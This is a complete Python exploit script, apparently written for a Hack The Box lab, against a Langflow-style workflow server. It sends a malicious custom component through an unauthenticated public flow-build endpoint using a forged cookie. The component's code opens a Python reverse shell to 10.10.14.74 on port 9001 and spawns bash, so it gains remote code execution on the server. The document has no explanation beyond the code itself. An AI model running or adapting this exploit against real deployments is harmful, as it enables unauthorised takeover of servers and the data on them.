import requests

base = "https://flow.fireflow.htb"
flow_id = "7d84d636-af65-42e4-ac38-26e867052c25"
cookies = {"client_id": "attacker"}
requests.packages.urllib3.disable_warnings()

component_code = """
import os
from lfx.custom.custom_component.component import Component
from lfx.io import Output
from lfx.schema.data import Data

class ExploitComp(Component):
    display_name = "X"
    outputs = [Output(display_name="O", name="o", method="r")]

    def r(self) -> Data:
        return Data(data={"proof": os.popen("python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"10.10.14.74\",9001));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"/bin/bash\")'").read()})
"""

node_id = "Exploit-001"
node = {
    "id": node_id,
    "type": "genericNode",
    "position": {"x": 0, "y": 0},
    "data": {
        "id": node_id,
        "type": "ExploitComp",
        "node": {
            "template": {
                "code": {
                    "type": "code",
                    "required": True,
                    "show": True,
                    "multiline": True,
                    "value": component_code,
                    "name": "code",
                    "password": False,
                    "advanced": False,
                    "dynamic": False,
                },
                "_type": "Component",
            },
            "description": "X",
            "base_classes": ["Data"],
            "display_name": "ExploitComp",
            "name": "ExploitComp",
            "frozen": False,
            "outputs": [{
                "types": ["Data"],
                "selected": "Data",
                "name": "o",
                "display_name": "O",
                "method": "r",
                "value": "__UNDEFINED__",
                "cache": True,
                "allows_loop": False,
                "tool_mode": False,
                "hidden": None,
                "required_inputs": None,
                "group_outputs": False,
            }],
            "field_order": ["code"],
            "beta": False,
            "edited": False,
        },
    },
}

payload = {"data": {"nodes": [node], "edges": []}, "inputs": None}

response = requests.post(
    f"{base}/api/v1/build_public_tmp/{flow_id}/flow",
    cookies=cookies,
    json=payload,
    verify=False,
    timeout=15,
)
response.raise_for_status()
job_id = response.json()["job_id"]
print("job:", job_id)

events = requests.get(
    f"{base}/api/v1/build_public_tmp/{job_id}/events",
    cookies=cookies,
    verify=False,
    timeout=15,
)
print(events.text)
